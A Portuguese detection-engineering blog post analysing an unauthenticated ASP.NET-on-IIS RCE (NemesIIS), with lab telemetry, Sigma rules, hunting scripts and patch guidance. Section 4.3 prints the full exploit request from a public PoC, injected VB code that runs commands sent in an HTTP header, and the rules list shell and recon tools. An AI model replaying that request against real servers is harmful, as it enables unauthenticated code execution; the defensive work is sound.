---
title: "NemesIIS (CVE-2026-142748): detecção e correção da RCE no ASP.NET sobre IIS"
url: "/blog/cve-2026-142748-nemesiis/"
date: 2026-12-10T21:00:00-03:00
lastmod: 2026-12-11T00:30:00-03:00
draft: false
description: "Análise da NemesIIS (CVE-2026-142748), telemetria gerada no canal Security, Sysmon e IIS, validação em laboratório com PoC pública, regras Sigma e correção."
tags: ["CVE-2026-142748", "NemesIIS", "IIS", "ASP.NET", "Sigma", "Threat Hunting", "4688", "4663", "Sysmon"]
categories: ["Detection Engineering", "Vulnerabilidades"]
authors: ["sandson"]
---

# 1. Introdução

A CVE-2026-142748 (NemesIIS, CVSS 9.8) é uma injeção de código no pipeline de compilação dinâmica do ASP.NET no .NET Framework. Uma requisição HTTP sem autenticação faz o servidor compilar e executar código do atacante dentro do `w3wp.exe`.

Não precisa de aplicação publicada: IIS com o recurso ASP.NET habilitado já basta, porque a cadeia pública usa um `.aspx` que vem com o Windows. ASP.NET Core e .NET 5+ não são afetados.

# 2. Como a falha funciona

A cadeia junta três fraquezas:

1. **Tratamento legado de caminhos.** Site sem `targetFramework` 4.6.2+ no `web.config` roda em modo legado, onde o ASP.NET interpreta `/.../` como "subir um diretório" e o IIS não. Acima de 259 caracteres, a validação de caminho cai numa rotina que não verifica esse padrão.
2. **Reescrita de sessão cookieless[^1].** O `aspnet_filter.dll`, presente sempre que o ASP.NET 4 está instalado, remove tokens `/(X(...))/` da URL. Com `..` antes da query, o ponteiro da query não é atualizado e parte dela vira caminho, escapando da validação do HTTP.sys e do limite de 260 caracteres.
3. **Injeção no gerador VB.NET.** O ASP.NET grava o caminho do arquivo no código gerado sem escape. O VB aceita aspas curvas (`“ ”`) como delimitador e U+2028 como quebra de linha. O código injetado vai num `Shared Sub New`, que roda antes do erro de caminho.

O alvo é o `default.aspx` do `aspnet_webadmin` no `C:\Windows\WinSxS`, compilado como VB por não declarar linguagem.

```mermaid
flowchart LR
    A[GET sem autenticação] --> B[aspnet_filter.dll<br/>remove token cookieless]
    B --> C[Modo legado<br/>/.../ vira ..]
    C --> D[default.aspx no WinSxS]
    D --> E[Caminho injetado<br/>no código VB]
    E --> F[vbc.exe compila]
    F --> G[Código no w3wp.exe<br/>IIS APPPOOL\...]
```

O código roda como a identidade do application pool, mas em campo já houve escalação de privilégios para SYSTEM (GodPotato, técnica do spooler), Cobalt Strike, Mallox, mineradores, roubo de machineKey e de segredos, conta local `svc_iis` + 6 hex e movimentação lateral para SQL Server interno.

# 3. Telemetria necessária

No canal Security, sem configuração, a exploração passa quase em branco. O mínimo:

```powershell
# 4688 com linha de comando (ParentProcessName vem desde o Server 2016)
auditpol /set /subcategory:"Process Creation" /success:enable
reg add "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit" /v ProcessCreationIncludeCmdLine_Enabled /t REG_DWORD /d 1 /f

# 4720/4732
auditpol /set /subcategory:"User Account Management" /success:enable
auditpol /set /subcategory:"Security Group Management" /success:enable
```

Para o 4663, uma SACL de leitura no arquivo portador. Nenhuma aplicação legítima lê esse arquivo, então o evento tem alta fidelidade. Rode como SYSTEM (os arquivos são do TrustedInstaller) e repita após cada atualização do .NET, que cria pastas novas no WinSxS:

```powershell
auditpol /set /subcategory:"File System" /success:enable
$rule = New-Object System.Security.AccessControl.FileSystemAuditRule('Everyone','ReadData','Success')
Get-ChildItem C:\Windows\WinSxS -Directory -Filter '*aspnet_webadmin_b03f5f7f11d50a3a*' |
  ForEach-Object { Get-ChildItem $_.FullName -Filter default.aspx -ErrorAction SilentlyContinue } |
  ForEach-Object { $a = Get-Acl $_.FullName -Audit; $a.AddAuditRule($rule); Set-Acl $_.FullName $a; $_.FullName }
```

No IIS, log W3C com `cs-uri-stem`, `cs-uri-query`, `cs(User-Agent)` e `c-ip`. Antes de ler, `netsh http flush logbuffer`.

Se houver Sysmon, os eventos úteis são o 1 (criação de processo, com `CurrentDirectory` e `ParentCommandLine`) e o 11 (DLL gerada em `Temporary ASP.NET Files`).

Na rede, um NIDS (no meu caso, o Suricata do Security Onion) vê a requisição antes da reescrita do IIS, desde que o tráfego HTTP chegue em claro até ele.

# 4. O ataque na telemetria

## 4.1. Árvore de processos observada

Montada a partir dos 4688, todos com `Creator Subject` = `IIS APPPOOL\DefaultAppPool` (`S-1-5-82-...`) e o mesmo Logon ID `0x7AB4E4`:

```text
w3wp.exe (0x1c20)
├── vbc.exe (0x91c)   /noconfig @"...\Temporary ASP.NET Files\root\e22c2559\92c7e946\huxkjhnf.cmdline"
│   └── conhost.exe 0xffffffff -ForceV1
├── vbc.exe (0x1fa8)  /noconfig @"...\Temporary ASP.NET Files\root\e22c2559\92c7e946\1mxvzra0.cmdline"
│   ├── conhost.exe 0xffffffff -ForceV1
│   └── cvtres.exe /NOLOGO /READONLY /MACHINE:IX86 "/OUT:C:\Windows\TEMP\RESA062.tmp" "...\1mxvzra0.res"
└── cmd.exe (0x1838)  "cmd.exe" /c whoami
    ├── conhost.exe 0xffffffff -ForceV1
    └── whoami.exe
```

Os três 4688 que importam:

```text
A new process has been created.

Creator Subject:
	Security ID:		S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415
	Account Name:		DefaultAppPool
	Account Domain:		IIS APPPOOL
	Logon ID:		0x7AB4E4

Target Subject:
	Security ID:		S-1-0-0
	Account Name:		-
	Account Domain:		-
	Logon ID:		0x0

Process Information:
	New Process ID:		0x1fa8
	New Process Name:	C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe
	Token Elevation Type:	%%1936
	Mandatory Label:		S-1-16-12288
	Creator Process ID:	0x1c20
	Creator Process Name:	C:\Windows\System32\inetsrv\w3wp.exe
	Process Command Line:	"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe" /noconfig @"C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\e22c2559\92c7e946\1mxvzra0.cmdline"
```

```text
A new process has been created.

Creator Subject:
	Security ID:		S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415
	Account Name:		DefaultAppPool
	Account Domain:		IIS APPPOOL
	Logon ID:		0x7AB4E4

Target Subject:
	Security ID:		S-1-0-0
	Account Name:		-
	Account Domain:		-
	Logon ID:		0x0

Process Information:
	New Process ID:		0x1838
	New Process Name:	C:\Windows\System32\cmd.exe
	Token Elevation Type:	%%1936
	Mandatory Label:		S-1-16-12288
	Creator Process ID:	0x1c20
	Creator Process Name:	C:\Windows\System32\inetsrv\w3wp.exe
	Process Command Line:	"cmd.exe" /c whoami
```

```text
A new process has been created.

Creator Subject:
	Security ID:		S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415
	Account Name:		DefaultAppPool
	Account Domain:		IIS APPPOOL
	Logon ID:		0x7AB4E4

Target Subject:
	Security ID:		S-1-0-0
	Account Name:		-
	Account Domain:		-
	Logon ID:		0x0

Process Information:
	New Process ID:		0x12ac
	New Process Name:	C:\Windows\System32\whoami.exe
	Token Elevation Type:	%%1936
	Mandatory Label:		S-1-16-12288
	Creator Process ID:	0x1838
	Creator Process Name:	C:\Windows\System32\cmd.exe
	Process Command Line:	whoami
```

Pontos de identificação:

| Indicador | Valor no lab |
|---|---|
| Pai do shell | `w3wp.exe`, não `vbc.exe` |
| Conta | `IIS APPPOOL\DefaultAppPool` (`S-1-5-82-...`) |
| Sequência | `vbc.exe` → `cmd.exe`, mesmo `Creator Process ID` (`0x1c20`) |
| Intervalo | menos de 400 ms entre o primeiro `vbc.exe` e o `cmd.exe` |
| Compilações | duas seguidas antes da execução |

`conhost.exe -ForceV1`, `cvtres.exe` e `C:\Windows\TEMP\RES*.tmp` aparecem em qualquer compilação legítima e não são indicadores.

## 4.2. Sysmon

O Sysmon registrou a DLL gerada pela compilação (evento 11) e o shell (evento 1). No evento 1, a regra genérica de web shell da config do Purple Team já disparou.

```text
File Executable Detected:
RuleName: Executable Written in Suspicious Directory - BASELINE
UtcTime: 2026-12-11 03:23:33.709
ProcessGuid: {022b41bf-6cb5-6b1b-0603-000000004c00}
ProcessId: 8104
User: IIS APPPOOL\DefaultAppPool
Image: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\vbc.exe
TargetFilename: C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files\root\e22c2559\92c7e946\App_Web_default.aspx.ddfd4ed.qnzd6sjs.dll
Hashes: MD5=2B7960FE5AC306B57850A8A7C2FA7353,SHA256=E58637C1F155D9FEBEA6A15A313D910002284329A6543701C566956B795AE6C5,IMPHASH=DAE02F32A21E03CE65412F6E56942DAA
```

```text
Process Create:
RuleName: CTI Purple Team - Command Execution Through Web Shell was Detected on Windows Server
UtcTime: 2026-12-11 03:23:33.749
ProcessGuid: {022b41bf-6cb5-6b1b-0903-000000004c00}
ProcessId: 6200
Image: C:\Windows\System32\cmd.exe
FileVersion: 10.0.17763.1697 (WinBuild.160101.0800)
Description: Windows Command Processor
Product: Microsoft® Windows® Operating System
Company: Microsoft Corporation
OriginalFileName: Cmd.Exe
CommandLine: "cmd.exe" /c whoami
CurrentDirectory: c:\windows\system32\inetsrv\
User: IIS APPPOOL\DefaultAppPool
LogonGuid: {022b41bf-3911-6b1b-e4b4-7a0000000000}
LogonId: 0x7AB4E4
TerminalSessionId: 0
IntegrityLevel: High
Hashes: MD5=911D039E71583A07320B32BDE22F8E22,SHA256=BC866CFCDDA37E24DC2634DC282C7A0E6F55209DA17A8FA105B07414C0E7C527,IMPHASH=272245E2988E1E430500B852C4FB5E18
ParentProcessGuid: {022b41bf-6aa0-6b1b-f302-000000004c00}
ParentProcessId: 7200
ParentImage: C:\Windows\System32\inetsrv\w3wp.exe
ParentCommandLine: c:\windows\system32\inetsrv\w3wp.exe -ap "DefaultAppPool" -v "v4.0" -l "webengine4.dll" -a \\.\pipe\iisipm248266fd-c961-4826-aa6f-455a989d3c6d -h "C:\inetpub\temp\apppools\DefaultAppPool\DefaultAppPool.config" -w "" -m 0 -t 20 -ta 0
ParentUser: IIS APPPOOL\DefaultAppPool
```

O nome da DLL entrega a página compilada: `App_Web_default.aspx.<hash>.<aleatório>.dll`. Num servidor cujo site não tem `default.aspx` em VB, uma DLL com esse nome compilada pelo `vbc.exe` não deveria existir. O hash muda a cada requisição por causa do nonce, então não serve como IOC.

## 4.3. Log do IIS

O IIS grava o `cs-uri-stem` já decodificado e em UTF-8. Na linha da requisição que funcionou, o separador de linha U+2028 e a aspa curva `”` aparecem como caracteres crus. As formas codificadas (`%E2%80%A8`, `%E2%80%9D`) não aparecem.

```powershell
netsh http flush logbuffer
$log = Get-ChildItem C:\inetpub\logs\LogFiles\W3SVC1\*.log | Sort-Object LastWriteTime | Select-Object -Last 1
$l = Get-Content $log.FullName -Encoding UTF8 | Select-String 'aspnet_webadmin' | Select-Object -Last 1
[pscustomobject]@{
  U2028_cru   = $l.Line.Contains([char]0x2028)
  Aspas_cruas = $l.Line.Contains([char]0x201D)
  Codificado  = $l.Line -match '%E2%80%A8|%E2%80%9D'
}
```

```text
U2028_cru Aspas_cruas Codificado
--------- ----------- ----------
     True        True      False
```

A requisição que executou (status 200), como chegou ao Graylog pelo NXLog. Os separadores U+2028 entre as linhas de VB podem aparecer como espaço dependendo de onde você lê:

```json
{
  "EventReceivedTime": "2026-12-11T00:45:07.447892-03:00",
  "SourceModuleName": "iis_w3c",
  "SourceModuleType": "im_file",
  "date": "2026-12-11",
  "time": "03:45:04",
  "s_ip": "192.168.56.10",
  "cs_method": "GET",
  "cs_uri_stem": "/:”,1) #If+P=0 End+Sub Shared+Sub+New Dim+c=HttpContext.Current Dim+i+As+New+Diagnostics.ProcessStartInfo(“cmd.exe”,Chr(47)&“c+”&c.Request.Headers(“X-C0”)) i.UseShellExecute=False i.RedirectStandardOutput=True i.RedirectStandardError=True'/ Dim+p=Diagnostics.Process.Start(i) Dim+t=p.StandardError.ReadToEndAsync() Dim+o=p.StandardOutput.ReadToEnd()&t.Result p.WaitForExit() Dim+b=Convert.ToBase64String(Text.Encoding.UTF8.GetBytes(o))'/ c.Response.AddHeader(“X-D”,Math.Max(0,b.Length-40000).ToString()) c.Response.AddHeader(“X-X”,p.ExitCode.ToString()) c.Response.AddHeader(“X-O”,b.Substring(0,Math.Min(b.Length,40000))) c.Response.End() End+Sub Sub+R(__ctrl) #Const+P=1'/ #End+If 'n60705709_9'/.../.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8/default.aspx/?\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..\\..",
  "cs_uri_query": "x",
  "s_port": 80,
  "cs_username": null,
  "c_ip": "192.168.56.101",
  "cs_user_agent": null,
  "cs_referer": null,
  "sc_status": 200,
  "sc_substatus": 0,
  "sc_win32_status": 0,
  "time_taken": 756,
  "EventTime": "2026-12-11T00:45:04.000000-03:00",
  "SourceName": "IIS-W3C",
  "Hostname": "kingslanding",
  "customer": "GOAD"
}
```

Nas linhas da execução também aparecem:

| Campo | Valor no lab |
|---|---|
| `cs(User-Agent)` | vazio (`-`) em todas as requisições |
| Rajada | 9 requisições do mesmo IP no mesmo segundo: 8 com 404 (pastas do WinSxS erradas) e a última com 200 |
| `time_taken` | 4 a 8 ms nas tentativas com 404, 756 ms na que compilou e executou |
| `cs-uri-stem` | `\..` no caminho (a barra invertida que estava na query) e `cs-uri-query` reduzido a `x` |

Duas consequências. A regra do log do IIS precisa procurar o caractere, não o código percentual. O código só serve para proxy e WAF, que registram a URL como chegou. E o coletor precisa ler o arquivo como UTF-8: lido como ANSI, o U+2028 vira três bytes sem sentido (`â€¨`) e a regra não casa.

## 4.4. Detecção em rede (Suricata no Security Onion)

O Security Onion do lab recebe uma cópia do tráfego e não fica no caminho das requisições. Os alertas vieram do Suricata, que nesse arranjo trabalha como NIDS: inspeciona, alerta e não bloqueia. As regras são do conjunto Emerging Threats:

{{< figure src="img2.png" caption="Figura 1. Alertas do Suricata no Security Onion." >}}
{{< figure src="img1.png" caption="Figura 2. Alertas do Security Onion no ElasticSearch durante a execução da PoC." >}}

<!-- TODO: colar o texto das regras (SID e conteúdo) depois de extrair do Security Onion -->

O Suricata vê a requisição como ela saiu do atacante, antes do HTTP.sys e do `aspnet_filter.dll`. Por isso a regra "Cookieless Token" dispara, enquanto o token não aparece no log do IIS (seção 4.3). Nesse ponto ele tem a mesma visibilidade de um WAF, mas não o mesmo papel: o WAF fica em linha e descarta a requisição antes de ela chegar ao IIS, e o NIDS só avisa. No lab, a PoC executou o `whoami` mesmo com os alertas disparando. Em produção, isso só vale para tráfego em claro ou com TLS terminado antes do sensor: com HTTPS direto no IIS, o Suricata vê só o handshake e a detecção fica com o log do IIS e com a telemetria do host.

# 5. Regras de detecção

Ordem de confiança: leitura do portador (4663), shell filho do `w3wp.exe`, compilação VB seguida de shell, padrões de URL. As regras de processo funcionam com 4688 (`ParentImage` → `ParentProcessName`, `Image` → `NewProcessName`) e com Sysmon 1.

## 5.1. Shell ou reconhecimento filho do w3wp.exe

Essa foi a regra que pegou a execução no lab, tanto pelo 4688 quanto pelo Sysmon 1.

```yaml
title: NemesIIS - Shell ou Reconhecimento Gerado pelo Processo do IIS
id: 63a95e9e-e030-40cb-87cd-9bd8a412451e
status: test
description: w3wp.exe iniciando interpretador de comandos ou utilitário de reconhecimento, padrão pós-exploração da CVE-2026-142748.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.initial-access
  - attack.t1190
  - attack.t1505.003
  - attack.t1059
  - cve.2026-142748
logsource:
  category: process_creation
  product: windows
detection:
  selection_parent:
    ParentImage|endswith: '\w3wp.exe'
  selection_child:
    Image|endswith:
      - '\cmd.exe'
      - '\powershell.exe'
      - '\pwsh.exe'
      - '\sqlps.exe'
      - '\whoami.exe'
      - '\hostname.exe'
      - '\nslookup.exe'
      - '\certutil.exe'
      - '\curl.exe'
      - '\mshta.exe'
      - '\net.exe'
      - '\net1.exe'
      - '\reg.exe'
      - '\rundll32.exe'
  condition: all of selection_*
falsepositives:
  - Aplicações legadas que chamam utilitários do sistema (excluir por CommandLine específica)
level: high
```

Sem o campo do pai, troque `selection_parent` por `SubjectDomainName: 'IIS APPPOOL'`, que no lab aparece no `Creator Subject` de todos os processos da cadeia.

## 5.2. Compilação VB seguida de shell

`w3wp.exe` gerando `vbc.exe` é normal (compilação após deploy ou reciclagem), por isso entra só como base da correlação. No lab o intervalo foi abaixo de 1 segundo; mantive 30 segundos para servidor carregado.

```yaml
title: NemesIIS - Compilação VB.NET Iniciada pelo Processo do IIS
id: c5003825-ac8b-4e0d-a7c6-d3d78bde529a
status: test
description: w3wp.exe iniciando vbc.exe. Base de correlação para a CVE-2026-142748.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.t1190
  - cve.2026-142748
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith: '\w3wp.exe'
    Image|endswith: '\vbc.exe'
  condition: selection
falsepositives:
  - Compilação legítima de páginas VB.NET
level: low
```

Durante o incidente ou hunting, agrupar o PID do criador (`ProcessId` no 4688, `ParentProcessId` no Sysmon). No lab, os dois `vbc.exe` e o `cmd.exe` saíram do mesmo `w3wp.exe` (`0x1c20`), o que elimina coincidência entre pools diferentes.

## 5.3. DLL de default.aspx compilada pelo vbc.exe (Sysmon 11)

Regra de apoio. Gera ruído em site VB.NET que tenha `default.aspx`. Em ambiente só C# fica limpa.

```yaml
title: NemesIIS - Assembly de default.aspx Compilado em VB pelo IIS
id: 12266176-b777-40ea-b8d7-0fafb9e13380
status: test
description: vbc.exe gravando App_Web_default.aspx.*.dll em Temporary ASP.NET Files, efeito da compilação do default.aspx do WinSxS na cadeia da CVE-2026-142748.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.initial-access
  - attack.t1190
  - cve.2026-142748
logsource:
  category: file_event
  product: windows
detection:
  selection:
    Image|endswith: '\vbc.exe'
    TargetFilename|contains|all:
      - '\Temporary ASP.NET Files\'
      - '\App_Web_default.aspx.'
    TargetFilename|endswith: '.dll'
  condition: selection
falsepositives:
  - Sites VB.NET com default.aspx, após deploy ou reciclagem do pool
level: medium
```

## 5.4. Leitura do portador no WinSxS (4663)

```yaml
title: NemesIIS - Leitura do default.aspx do aspnet_webadmin no WinSxS pelo IIS
id: 8788f5fd-dc02-4dc5-85bf-0f6b6dc2c770
status: experimental
description: w3wp.exe lendo o arquivo portador da cadeia pública da CVE-2026-142748. Requer SACL ReadData no arquivo.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.initial-access
  - attack.t1190
  - cve.2026-142748
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4663
    ProcessName|endswith: '\w3wp.exe'
    ObjectName|contains|all:
      - '\WinSxS\'
      - 'aspnet_webadmin'
    ObjectName|endswith: '\default.aspx'
  condition: selection
falsepositives:
  - Nenhum conhecido
level: critical
```

## 5.5. Pós-exploração: machineKey, marcadores e conta de backdoor

A PoC não gera esses eventos; eles vêm do que as campanhas fizeram depois do acesso.

```yaml
title: NemesIIS - Coleta de machineKey ou Marcadores de Execução
id: 224881c4-3742-4d2f-8aad-5fa7e2fc8876
status: experimental
description: Leitura de AutoGenKeys/machineKey, marcadores de teste e saída em C:\Windows\Temp\o_<6>.txt.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.credential-access
  - attack.t1552.001
  - attack.t1552.002
  - cve.2026-142748
logsource:
  category: process_creation
  product: windows
detection:
  selection_keys:
    CommandLine|contains:
      - 'AutoGenKeys'
      - 'machineKey'
      - 'NEMESIIS-'
  selection_output:
    CommandLine|re: '(?i)\\Windows\\Temp\\o_[a-z0-9]{6}\.txt'
  condition: 1 of selection_*
falsepositives:
  - Administrador consultando machineKey manualmente
level: high
```
```yaml
title: NemesIIS - Criação de Conta Local svc_iis
id: cf8b1d73-9d0d-4924-bec9-640e4d77e517
status: experimental
description: Conta svc_iis + 6 hex criada como backdoor após exploração da CVE-2026-142748.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.persistence
  - attack.t1136.001
  - cve.2026-142748
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4720
    TargetUserName|re: '(?i)^svc_iis[0-9a-f]{6}$'
  condition: selection
level: critical
```

## 5.6. Requisições no log do IIS

Indica tentativa, não sucesso. Além dos padrões da cadeia, incluí o que a PoC deixa: requisição sem `User-Agent` com `/.../` no caminho e palavras-chave do VB injetado. No log do IIS valem os caracteres crus (seção 4.3). As formas `%E2%80%...` ficam na regra para quem aplica a mesma lógica em log de proxy ou WAF.

```yaml
title: NemesIIS - Padrões de Requisição de Exploração no Log do IIS
id: 04888881-c893-4ed3-a698-6b2f222376a0
status: experimental
description: Traços da cadeia pública da CVE-2026-142748 no caminho da requisição.
author: Sandson Costa
date: 2026-12-10
tags:
  - attack.initial-access
  - attack.t1190
  - cve.2026-142748
logsource:
  category: webserver
detection:
  selection_carrier:
    cs-uri-stem|contains:
      - 'aspnet_webadmin'
      - '/Windows/WinSxS/'
      - 'Shared+Sub+New'
      - 'Shared%20Sub%20New'
      - 'ProcessStartInfo'
      - 'HttpContext.Current'
  selection_linesep:
    cs-uri-stem|contains:
      - "\u2028"
      - '%E2%80%A8'
      - '%E2%80%A9'
  selection_dots:
    cs-uri-stem|contains: '/.../'
  selection_quotes:
    cs-uri-stem|contains:
      - "\u201C"
      - "\u201D"
      - "\uFF02"
      - '%E2%80%9C'
      - '%E2%80%9D'
  selection_noua:
    cs-user-agent: '-'
  condition: selection_carrier or selection_linesep or (selection_dots and (selection_quotes or selection_noua))
falsepositives:
  - Scanners autorizados
level: high
```

Para hunting retroativo nos logs desde 8/12:

```powershell
netsh http flush logbuffer | Out-Null
$pat = 'aspnet_webadmin|/Windows/WinSxS/|/\.\.\./|%E2%80%A[89]|[\u2028\u201C\u201D\uFF02]|Shared[+\s]Sub[+\s]New|ProcessStartInfo|o_[a-z0-9]{6}\.txt'
Get-ChildItem C:\inetpub\logs\LogFiles\W3SVC*\*.log | Where-Object LastWriteTime -ge '2026-12-08' |
  Select-String -Pattern $pat | Select-Object Filename, LineNumber, Line
```

Case por padrão no arquivo inteiro e alinhe o horário com o event log: há relatos de HTTP.sys gravando horário congelado depois de ajuste de relógio. Procure também várias requisições: a PoC faz várias tentativas seguidas do mesmo IP, com tamanhos de caminho diferentes e respostas 404/500, antes da que funciona.

# 6. Correção

## 6.1. Verificar exposição

Exposto = W3SVC + ASP.NET (3.5 ou 4.x) + `System.Web.dll` abaixo da build corrigida. Não use o `Get-HotFix`: o KB aparece antes do reboot, enquanto o `w3wp.exe` ainda carrega a DLL antiga. Também não use o UBR do Windows, que o pacote do .NET não altera.

```powershell
$rel   = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\NET Framework Setup\NDP\v4\Full').Release
$ver   = [version](Get-Item "$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll").VersionInfo.ProductVersion
$fixed = if ($rel -ge 533320) { '4.8.9366.0' } elseif ($rel -ge 528040) { '4.8.4813.0' } else { '4.7.4152.0' }
$pend  = Test-Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Component Based Servicing\RebootPending'
'{0} | System.Web {1} (corrigida: {2}) | reboot pendente: {3} | {4}' -f $env:COMPUTERNAME, $ver, $fixed, $pend,
  $(if ($ver -ge [version]$fixed -and -not $pend) { 'CORRIGIDO' } else { 'EXPOSTO' })
```

Isso cobre o runtime 4.x. Com ASP.NET 3.5 instalado, confira também o `System.Web.dll` em `Framework64\v2.0.50727` contra a build listada pela MSRC.

## 6.2. Aplicar

| Windows Server | .NET | KB | Build corrigida |
|---|---|---|---|
| 2025 | 4.8.1 | KB5137282 | 4.8.9366.0 |
| 2022 | 4.8.1 | KB5137284 | 4.8.9366.0 |
| 2022 | 4.8 | KB5137287 | 4.8.4813.0 |
| 2019 | 4.8 | KB5137289 | 4.8.4813.0 |
| 2019 | 4.6.2–4.7.2 | KB5137290 | 4.7.4152.0 |
| 2016 | 4.8 | KB5137295 | 4.8.4813.0 |
| 2016 | 4.6.2–4.7.2 | KB5134786 (CU de dezembro) | 4.7.4152.0 |
| 2012 / 2012 R2 | — | sem correção | — |

Fonte final: tabela da MSRC. Algumas publicações citam KBs que não constam nos dados da Microsoft.

1. Instale o KB do .NET. No Server 2019, 2022 e 2025 ele é separado do CU do Windows; servidor só com o CU continua exposto.
2. Instale também o update out-of-band de 10/12 do Windows. Ele é cumulativo e corrige a CVE-2026-145705 (iis2bleed, vazamento de `web.config` pelo HTTP.sys) e a CVE-2026-105519 (bypass de restrição de acesso no IIS, explorada).
3. Reinicie o servidor. Reciclar o pool não basta.
4. Valide pelo `System.Web.dll`.

## 6.3. Mitigação até o patch

Não há configuração do IIS que desligue a falha. Para fechar a cadeia publicada (não a injeção), desligue o modo legado por site. A chave em `appSettings` é a forma que chega ao `w3wp.exe`. O elemento `<runtime><AppContextSwitchOverrides>` é ignorado:

```xml
<configuration>
  <appSettings>
    <add key="AppContext.SetSwitch:Switch.System.IO.UseLegacyPathHandling" value="false" />
  </appSettings>
</configuration>
```

`<httpRuntime targetFramework="4.8" />` também funciona, mas ativa todas as mudanças de comportamento do 4.5+ na aplicação. Teste antes. Complemente com as regras de WAF e remova o ASP.NET onde não é usado. Server 2012/2012 R2: tirar da internet ou migrar.

## 6.4. Se houve exploração

Patch não remove quem já entrou. Em servidor com indício:

1. Isole mantendo ligado e copie para fora os logs do IIS, o Security, `C:\Windows\Temp` e `Temporary ASP.NET Files`. As DLLs `App_Web_*` compiladas no período contêm o código que o atacante injetou e servem para a análise.
2. Aplique o patch do .NET e do Windows antes de trocar as chaves, para que não vazem de novo pelo iis2bleed.
3. Gere nova machineKey em todos os sites e nós do farm, incluindo as chaves automáticas em `HKLM\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys`. Uma chave roubada permite forjar ViewState e voltar a executar código no servidor já corrigido.
4. Rotacione connection strings, credenciais de serviço e chaves de API que o pool conseguia ler.
5. Reconstrua a partir de imagem confiável se algo rodou como SYSTEM ou se apareceu binário dropado.

# 7. Referências

- [Security Update Guide - CVE-2026-142748](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748) — Microsoft: advisory oficial, KBs e builds corrigidas.
- [Addressing NemesIIS (CVE-2026-142748): upgrade guidance and Azure WAF mitigations](https://techcommunity.microsoft.com/blog/azurenetworksecurityblog/addressing-cve-2026-142748-upgrade-guidance-and-azure-waf-mitigations/4580359) — Microsoft Tech Community: orientação de atualização e regras de WAF.
- [Known Exploited Vulnerabilities Catalog - CVE-2026-142748](https://www.cisa.gov/known-exploited-vulnerabilities-catalog?field_cve=CVE-2026-142748) — CISA: inclusão no KEV e prazo.
- [NemesIIS write-up](https://www.slcyber.io/research/nemesiis-writeup) — Searchlight Cyber: análise técnica da cadeia.
- [NemesIIS exploitation in IIS and ASP.NET](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet) — Huntress: exploração observada e artefatos no host.
- [Customer guidance for the out-of-band IIS security update CVE-2026-105519](https://www.microsoft.com/en-us/msrc/blog/2026/12/customer-guidance-for-the-out-of-band-iis-security-update-cve-2026-105519) — Microsoft MSRC: update out-of-band de 10/12.
- [iis2bleed](https://iis2bleed.com/) — Pesquisadores do iis2bleed: CVE-2026-145705 e vazamento de web.config.
- [NemesIIS-CVE-2026-142748](https://github.com/painoob/NemesIIS-CVE-2026-142748) — painoob (GitHub): PoC usada no laboratório.

<!-- TODO referências sem URL confirmada: Bitdefender (Technical Advisory: NemesIIS...), Wiz (NemesIIS ... Everything you need to know), computingforgeeks (NemesIIS CVE-2026-142748: Check, Patch and Hunt) -->

[^1]: No ASP.NET, a sessão cookieless (`<sessionState cookieless="true">`) leva o identificador de sessão dentro da própria URL, num segmento como `/(S(id))/`, em vez de usar cookie. O `aspnet_filter.dll` retira esse segmento da URL antes de o ASP.NET processar a requisição, e é nessa reescrita que está o segundo elo da cadeia.